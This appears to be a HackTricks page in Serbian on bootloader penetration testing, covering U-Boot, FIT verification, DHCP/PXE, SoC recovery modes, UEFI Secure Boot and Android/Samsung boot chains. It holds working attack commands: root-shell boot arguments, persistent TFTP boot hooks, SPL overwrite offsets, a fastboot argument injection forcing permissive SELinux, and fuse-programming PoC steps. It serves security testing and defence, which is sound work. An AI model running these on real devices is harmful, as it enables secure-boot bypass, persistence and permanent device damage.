# <span class="translation-source-anchor" id="bootloader-testing"></span>Testiranje bootloadera

{{#include ../../banners/hacktricks-training.md}}

Sledeći koraci se preporučuju za izmenu konfiguracija pokretanja uređaja i testiranje bootloadera kao što su U-Boot i učitavači klase UEFI. Usredsredite se na postizanje ranog izvršavanja koda, procenu zaštite od nevažećih potpisa i vraćanja na stariju verziju, kao i zloupotrebu putanja za oporavak ili mrežno pokretanje.

Povezano: zaobilaženje bezbednog pokretanja na MediaTek uređajima zakrpom bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Brzi uspesi sa U-Boot-om i zloupotreba okruženja

1. Pristup ljusci interpretera
   - Tokom pokretanja pritisnite poznati taster za prekid (često bilo koji taster, 0, razmaknica ili sekvenca „magičnih“ tastera specifična za ploču) pre nego što se izvrši `bootcmd` da biste otvorili U-Boot prompt.<sup>[[1]](#references)</sup>

2. Pregled stanja pokretanja i promenljivih
   - Korisne komande:
     - `printenv` (ispis promenljivih okruženja)
     - `bdinfo` (informacije o ploči, memorijske adrese)
     - `help bootm; help booti; help bootz` (podržani načini pokretanja jezgra)
     - `help ext4load; help fatload; help tftpboot` (dostupni učitavači)

3. Izmena argumenata pokretanja da biste dobili root ljusku
   - Dodajte `init=/bin/sh` kako bi se jezgro pokrenulo u ljusci umesto u uobičajenom init procesu:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Mrežno pokretanje sa vašeg TFTP servera
   - Konfigurišite mrežu i preuzmite kernel/FIT sliku sa lokalne mreže:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Trajno sačuvajte izmene preko okruženja
   - Ako skladište promenljivih okruženja nije zaštićeno od upisa, možete trajno sačuvati kontrolu:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Proverite promenljive kao što su `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` koje utiču na putanje za rezervno pokretanje. Pogrešno podešene vrednosti mogu omogućiti ponovljene prekide pokretanja i pristup ljusci.

6. Proverite funkcije za otklanjanje grešaka i nebezbedne funkcije
   - Potražite: `bootdelay` > 0, onemogućeno `autoboot`, neograničen pristup komandama `usb start; fatload usb 0:1 ...`, mogućnost korišćenja komandi `loady`/`loads` preko serijske veze, `env import` sa nepouzdanih medija i jezgra/ramdiskove učitane bez provere potpisa.

7. Testiranje U-Boot slika i provere
   - Ako platforma tvrdi da podržava bezbedno/verifikovano pokretanje pomoću FIT slika, isprobajte i nepotpisane i izmenjene slike:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Odsustvo opcije `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` ili ponašanje starog tipa `verify=n` često omogućava pokretanje proizvoljnih sadržaja.
   - Ne zaustavljajte se na jednostavnom rezultatu dozvoli/odbaci: nedavno istraživanje FIT-a pokazalo je da sama putanja provere može biti površina napada pre autentifikacije. Testirajte negativne slučajeve za spoljašnje FIT podatke (`data-offset`, `data-position`, `data-size`), izbor potpisane konfiguracije, `loadables` i rukovanje slojevima / `extra-conf`.
   - Ako imate odgovarajuće izvorno stablo, `test/vboot/vboot_test.sh` je brz način da reprodukujete ponašanje provere FIT-a u U-Boot sandbox okruženju pre testiranja na stvarnom hardveru.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` i tokovi pokretanja skripti
   - U savremenim verzijama U-Boot-a, `bootcmd` je često samo omotač oko Standard Boot-a. To znači da mediji na koje može da se upisuje, PXE ili SPI fleš mogu predstavljati stvarnu granicu poverenja, čak i kada vidljivo okruženje deluje bezazleno.
   - `extlinux` bootmeth traži `extlinux/extlinux.conf` u direktorijumima `/` i `/boot`; bootmeth za skripte najpre traži `boot.scr.uimg`, a zatim `boot.scr`. Pri pokretanju preko mreže, naziv datoteke skripte može poticati iz `boot_script_dhcp`.
   - Korisne komande za početnu analizu:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Slučajevi zloupotrebe koje treba testirati: USB/SD mediji pod kontrolom napadača koji su ranije navedeni u `boot_targets`, datoteka `/boot/extlinux/extlinux.conf` u koju može da se upisuje, zlonamerni TFTP server koji isporučuje `boot.scr` ili izvršavanje skripte sa SPI-ja putem `script_offset_f`.
   - Ako se platforma oslanja na proveru FIT-a, uverite se da su konfiguracije potpisane na nivou konfiguracije, a ne samo za svaku sliku pojedinačno; `required-mode=all` je stroži režim od prihvatanja bilo kog pojedinačnog obaveznog ključa.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>SPL spoljne FIT podatke kopira pre provere

Pri učitavanju FIT-a u SPL-u, ispravan potpis konfiguracije ne znači da su metapodaci spoljnog sadržaja bezbedni. U-Boot izuzima `data-position`, `data-offset` i `data-size` iz svojstava potpisane konfiguracije. U pogođenim putanjama `load_simple_fit()`, SPL iz tih polja izvodi pomeraj izvora i dužinu kopiranja, a zatim poziva `info->read()` **pre** provere heša slike. Zato posebno napravljen FIT na mediju za pokretanje na koji može da se upisuje može da prepiše RAM bez falsifikovanja potpisa. Potpisano svojstvo `load` obično određuje odredište, pa najpre utvrdite da li kopiranje prevelikog obima može da dosegne stek ili druge kontrolne podatke sa te adrese.<sup>[[15]](#references)[[16]](#references)</sup>

Pratite stvarni učitavač i mapu memorije na ploči umesto da pretpostavite da se čita iz fleša: demonstrirani RAM učitavač stigao je do `spl_ram_load_read()` i `memcpy()`. Na mestu poziva zabeležite `fit_offset` i eventualnu osnovnu adresu FIT-a koju dodaje čitač, dužinu bloka učitavača (`spl_get_bl_len(info)`), poravnanje specifično za određenu granu, izračunati `read_offset` i veličinu prenosa `size`, odredište `src_ptr` i lokaciju sačuvane povratne adrese. Proverite da li neprekinuti mapirani izvorni region pokriva potrebnu udaljenost kopiranja, da li se preklapa sa odredištem i da li bajtovi na mestu izvora mogu da obezbede pokazivač u FIT podatke pod kontrolom napadača. Opšta [tehnika delimičnog prepisivanja povratne adrese](../../binary-exploitation/stack-overflow/ret2win/) primenljiva je ako potpuni pokazivač ne može da zadovolji ograničenja poravnanja učitavača.<sup>[[16]](#references)</sup>

U testnoj verziji za AST2600 sa 32-bitnim adresama koju su koristili istraživači, `src_ptr` je bio `0x80001000`, a sačuvana povratna adresa funkcije `memcpy` nalazila se na adresi `0x902ffe24`. Koristili su uzvodnu verziju izmenjenu OpenBMC pomoćnim funkcijama za smeštaj steka i poravnanje: RAM čitač je dodao osnovnu adresu FIT-a `0x10000`, a te pomoćne funkcije zaokružile su pomeraj izvora naniže na vrednost poravnatu sa `ARCH_DMA_MINALIGN` (64 bajta). Korisni pokazivač u little-endian redosledu bajtova na adresi `0x902fffe4` i kopiranje koje se završilo jedan bajt pre cilja promenili su samo tri najniža bajta sačuvane povratne adrese, čuvajući njen poznati nulti najviši bajt. Uzvodni RAM učitavač umesto toga koristi dužinu bloka od jednog bajta, pa ovo poravnanje od 64 bajta i zaobilazno rešenje sa delimičnim prepisivanjem nisu opšti zahtevi za SPL. Za svaku verziju ponovo izvedite adrese, dužinu bloka učitavača i obim kopiranja. U izvornom proračunu ispod, `fit_offset` označava efektivno dodavanje osnovne adrese FIT-a koje obavlja RAM čitač, a ne nužno argument prosleđen funkciji `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Исправка у узводном коду ограничава и сирови `data-size` и величину преноса **поравнату на блок** пре `info->read()`. Путања за преклапање прослеђује стварни капацитет бафера, док други позиваоци користе `CONFIG_SYS_BOOTM_LEN`, што је само лабава горња граница, а не доказ да на одредишту има толико слободне меморије. Када процењујете изведену верзију произвођача, проверите да ли су те провере присутне и упоредите дозвољени опсег копирања са стварним SPL стеком плоче и резервисаним областима.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Површина напада при мрежном покретању (DHCP/PXE) и лажни сервери

9. Фазирање параметара PXE/DHCP
   - У застарелој U-Boot обради BOOTP/DHCP протокола било је проблема са безбедношћу меморије. На пример, CVE‑2024‑42040 описује откривање меморије путем посебно обликованих DHCP одговора који могу да пошаљу бајтове из U-Boot меморије назад преко мреже.<sup>[[4]](#references)</sup> Тестирајте путање кода DHCP/PXE-а прекомерно дугим вредностима и вредностима на границама случајева (опција 67 bootfile-name, опције произвођача, поља file/servername) и пратите да ли долази до заглављивања или цурења података.
   - Минимални исечак Scapy кода за оптерећивање параметара покретања при мрежном покретању:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Такође проверите да ли се поља имена датотеке PXE-а прослеђују коду љуске/учитавача без санитизације када су повезана са скриптама за обезбеђивање на страни ОС-а.

10. Тестирање убризгавања команди преко лажног DHCP сервера
   - Подесите лажну DHCP/PXE услугу и покушајте да убризгате знакове у поља имена датотеке или опција како бисте дошли до тумача команди у каснијим фазама ланца покретања. Добро послуже Metasploit-ов DHCP модул auxiliary, `dnsmasq` или прилагођене Scapy скрипте. Најпре изолујте лабораторијску мрежу.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Режими опоравка SoC ROM-а који надјачавају уобичајено покретање

Многи SoC-ови имају режим „учитавача“ у BootROM-у који прихвата код преко USB/UART-а чак и када су слике у флеш меморији неисправне. Ако осигурачи за безбедно покретање нису програмирани, то може да омогући произвољно извршавање кода у врло раној фази ланца покретања.

- NXP i.MX (режим серијског преузимања)
  - Алати: `uuu` (mfgtools3) или `imx-usb-loader`.
  - Пример: `imx-usb-loader u-boot.imx` за пренос и покретање прилагођеног U-Boot-а из RAM-а.
- Allwinner (FEL)
  - Алат: `sunxi-fel`.
  - Пример: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` или `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Алат: `rkdeveloptool`.
  - Пример: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` за учитавање учитавача и отпремање прилагођеног U-Boot-а.

Процените да ли су eFuse/OTP осигурачи за безбедно покретање на уређају програмирани. Ако нису, режими преузимања BootROM-а често заобилазе сваку проверу на вишем нивоу (U-Boot, кернел, rootfs) тако што директно извршавају ваш кориснички терет прве фазе из SRAM/DRAM меморије.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI/PC покретачи система: брзе провере

11. Неовлашћене измене ESP-а, враћање на старију верзију и тестирање уписа кључева
   - Монтирајте EFI System Partition (ESP) и проверите да ли садржи компоненте покретача: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, путање до логотипа произвођача.
   - Кад год је могуће, из оперативног система испишите стање Secure Boot-а и базе података кључева:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Ако је платформа у режиму Setup Mode, прихвата упис кључева без аутентификације или се испоручује са тестним/подразумеваним кључем Platform Key (PKfail класа), локални администратор или нападач са физичким приступом може да упише сопствене KEK/db кључеве и да Secure Boot и даље изгледа „омогућен“, док се покрећу произвољни EFI бинарни фајлови.<sup>[[3]](#references)</sup>
   - Покушајте да покренете систем са потписаним компонентама покретача чија је верзија враћена уназад или за које се зна да су рањиве, ако опозиви Secure Boot-а (dbx) нису ажурни. Ако платформа и даље верује старим shim-овима/покретачима система, често можете да учитате сопствени кернел или `grub.cfg` са ESP-а и тиме успоставите постојаност.
   - У оперативном систему Windows, закрпљени рачунари и даље могу да прихвате рањиве потписане покретаче система ако у фирмверском `dbx` недостаје потписник `Microsoft Windows Production PCA 2011`, као што је уочено код BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Заобилазно решење типа Baton Drop може да упише нападачев MOK; а затим легитимни shim може при каснијим покретањима да учита EFI корисни терет потписан тим кључем.<sup>[[12]](#references)[[13]](#references)</sup> Каснији опозив старог Windows потписника не уклања уписани MOK, па путања заснована на shim-у може да опстане ако се том shim-у и даље верује.<sup>[[12]](#references)</sup>
   - Пре тестирања овог пута враћања на старију верзију на овлашћеном UEFI рачунару, проверите **ефективно стање опозива у фирмверу**, а не само историју ажурирања Windows-а.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft даје ову проверу у PowerShell-у са повишеним привилегијама, која не мења систем, за потписника из 2011. године у `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     Резултат `False` само је повод за даљу проверу: у лабораторији у којој је могућ опоравак потврдите стање конкретне потписане компоненте покретача и других опозива.<sup>[[12]](#references)[[14]](#references)</sup> Ажурирање регистра на чекању или истекли сертификат за потписивање нису исто што и довршен опозив у `dbx`.<sup>[[13]](#references)[[14]](#references)</sup>

12. Тестирање застарелог shim-а / SBAT-а / опозива у dbx-у
   - Стари shim-ови које је потписао Microsoft и изведене верзије произвођача и даље могу да послуже као путања за покретачки комплет типа BYOVD ако су опозиви застарели. У изолованој лабораторији поставите историјски рањив shim на ESP и покушајте да ланчано учитате сопствени `grubx64.efi` или кернел.<sup>[[11]](#references)</sup>
   - Brza provera:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Ако shim и даље ради иако се налази на листи опозива, фирмвер/оперативни систем има застарела ажурирања `dbx` или верује изведеном покретачу који никада није наследио upstream SBAT заштите.

13. Грешке у обради логотипа при покретању (класа LogoFAIL)
   - Више фирмвера произвођача оригиналне опреме (OEM)/IBV било је рањиво на недостатке у обради слика у DXE коду који обрађује логотипе при покретању. Ако нападач може да постави посебно припремљену слику на ESP, на путању специфичну за произвођача (нпр. `\EFI\<vendor>\logo\*.bmp`), и поново покрене систем, извршавање кода током ране фазе покретања може бити могуће чак и када је Secure Boot омогућен. Проверите да ли платформа прихвата логотипе које доставља корисник и да ли се тим путањама може приступити ради уписа из оперативног система.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Недостаци поверења у Android/Qualcomm ABL + GBL (Android 16)

На уређајима са Android-ом 16 који користе Qualcomm-ов ABL за учитавање **Generic Bootloader Library (GBL)**, проверите да ли ABL **аутентификује** UEFI апликацију коју учитава са партиције `efisp`. Ако ABL проверава само **присуство** UEFI апликације и не проверава потписе, могућност уписа на `efisp` омогућава **извршавање непотписаног кода пре покретања ОС-а** при покретању.<sup>[[6]](#references)[[7]](#references)</sup>

Практичне провере и начини злоупотребе:

- **примитив за упис у efisp**: Потребан вам је начин да упишете прилагођену UEFI апликацију у `efisp` (root/привилеговани сервис, грешка у OEM апликацији, путања за опоравак/fastboot). Без тога, до пропуста у GBL учитавању није могуће непосредно доћи.<sup>[[6]](#references)</sup>
- **убацивање аргумената у fastboot OEM** (грешка у ABL-у): Неке верзије прихватају додатне токене у `fastboot oem set-gpu-preemption` и додају их у командну линију језгра. Ово се може искористити за наметање попустљивог SELinux режима, чиме се омогућава упис у заштићене партиције:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Ако је уређај закрпљен, команда би требало да одбије додатне аргументе.<sup>[[5]](#references)[[6]](#references)</sup>
- **Откључавање покретачког програма помоћу трајних заставица**: Корисни терет у фази покретања може да промени трајне заставице откључавања (нпр. `is_unlocked=1`, `is_unlocked_critical=1`) како би опонашао `fastboot oem unlock`, без провера OEM сервера/одобрења. Ово је трајна промена стања која остаје и после следећег поновног покретања.<sup>[[6]](#references)</sup>

Напомене за одбрану/тријажу:

- Проверите да ли ABL проверава потпис GBL/UEFI корисног терета из `efisp`. Ако не, третирајте `efisp` као површину високог ризика за постојаност.
- Проверите да ли су ABL fastboot OEM руковаоци закрпљени тако да **проверавају број аргумената** и одбијају додатне токене.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Преписивање повратног позива компресованог преузимања у Samsung S-LK-у и програмирање KEY2 осигурача

S-LK PoC реализује ову локалну USB путању за Exynos `s5e8825` и `s5e9925`; сам назив модела није довољан да би се утврдила компатибилност.<sup>[[17]](#references)</sup> Учитава програм за учитавање преко протокола за преузимање Odin, затим унапређује излаз компресованог преузимања док USB повратни позив не постане доступан, па га замењује показивачем на припремљени код.<sup>[[19]](#references)</sup> Његов разрешивач одређује повратни позив, распоред бафера, рутина за блоковски улаз/излаз и извршну мапу на основу достављене LK слике и одбија неочекиване распореде, али не може да потврди да уређај користи ту исту слику.<sup>[[18]](#references)</sup> За разлику од путање преузимања BootROM-а без програмираних осигурача, овај приступ најпре постиже извршавање кода у покренутом покретачком програму, а затим мења његово стање поверења.<sup>[[19]](#references)[[21]](#references)</sup>

Користите одговарајућу архиву стандардног покретачког програма и PIT уређаја, са материјалом за потписивање који очекује `sign_bl.py`.<sup>[[20]](#references)</sup> Алат за потписивање проверава идентитет производа BL/PIT и величине партиција пре уписивања поново потписаних излазних датотека.<sup>[[20]](#references)</sup> Пре коришћења поступка потписивања, направите Rust Android алат за поновно потписивање из овог репозиторијума помоћу Cargo-а.<sup>[[17]](#references)</sup> Скрипта за изградњу позива разрешивач помераја и припрема покретачки програм и PIT за његов програм за учитавање; немојте поново користити помераје нити пакет из друге изградње.<sup>[[22]](#references)</sup> Када имате libusb приступ телефону у режиму Odin, документовани поступак је:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Програм за учитавање проверава пакет и мапирања PIT-а, позива OTP сервис да упише и активира Secure Boot KEY2, затим уписује слике покретачког програма и PIT помоћу LK рутина за блоковски улаз/излаз, уз проверу хеш вредности прочитаних података.<sup>[[21]](#references)</sup> **Осигурач се програмира пре уписивања**: каснија грешка при уписивању у флеш меморију може да промени стање поверења, а да скуп слика које се међусобно подударају не буде комплетан.<sup>[[21]](#references)</sup> Третирајте ово као операцију ланца покретања код које је важно да постоји могућност опоравка, а не као откључавање опште намене за друге Samsung платформе.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Опрез у вези са хардвером

Будите опрезни при раду са SPI/NAND флеш меморијом током раног покретања (нпр. уземљивање пинова ради заобилажења читања) и увек консултујте технички лист флеш меморије. Кратки спојеви у погрешном тренутку могу да оштете уређај или програматор.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Напомене и додатни савети

- Пробајте `env export -t ${loadaddr}` и `env import -t ${loadaddr}` да бисте пребацивали блокове окружења између RAM-а и складишта; неке платформе дозвољавају увоз окружења са преносивог медијума без потврде идентитета.
- За постојаност на системима заснованим на Linux-у који се покрећу преко `extlinux.conf`, често је довољно изменити линију `APPEND` (да би се убацило `init=/bin/sh` или `rd.break`) на партицији за покретање, ако се не спроводе провере потписа.
- Ako cilj koristi ažuriranja sa dva slota / A/B, pogledajte tehnike zaštite od vraćanja na stariju verziju i neusaglašenosti slotova u [pregledu analize firmvera](README.md) kako ne biste propustili propuste u poverenju koji postoje samo u programu za ažuriranje, izvan samog pokretačkog programa.
- Ako korisnički prostor obezbeđuje `fw_printenv/fw_setenv`, proverite da li `/etc/fw_env.config` odgovara stvarnoj memoriji za skladištenje promenljivih okruženja. Pogrešno podešeni pomaci omogućavaju čitanje/upisivanje u pogrešan MTD region.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Metodologija testiranja bezbednosti firmvera](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Otkrivanje ranjivosti LogoFAIL: opasnosti obrade slika tokom pokretanja sistema](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: nepouzdani ključevi platforme podrivaju bezbedno pokretanje u UEFI ekosistemu](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Detalji o CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Preduhitreni: otključavanje uređaja Xiaomi pomoću dva nesanitizovana niza](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Eksploatacija Qualcomm Snapdragon 8 Elite GBL omogućava napadačima da otključaju pokretačke programe](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Arhitektura generičkog pokretačkog programa (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: ispravka prosleđivanja nepouzdanog ulaza u komandnu liniju jezgra](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: dodata provera komande set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Nepodoban za pokretanje: narušavanje U-Boot provere FIT potpisa](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Napomena o ranjivosti VU#616257 – Microsoftom potpisani UEFI shim pokretački programi ranjivi na zaobilaženje bezbednog pokretanja](https://kb.cert.org/vuls/id/616257)
- [12] [UEFI bootkit BlackLotus: mit potvrđen](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: UEFI bootkit nalik na BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Upravljanje opozivima programa Windows Boot Manager za promene bezbednog pokretanja](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot zakrpa: ograničavanje veličine spoljnih podataka pre njihovog čitanja](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Skrivene prednosti: zaobilaženje provere potpisa u U-Boot SPL-u](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: učitavanje nepotpisanog koda za S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Razrešivač pomaka platforme S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin učitavač i upravljački program za osigurače](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Postupak potpisivanja pokretačkog programa i PIT-a za S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK payload učitavača](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Skripta za izgradnju S-LK učitavača](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
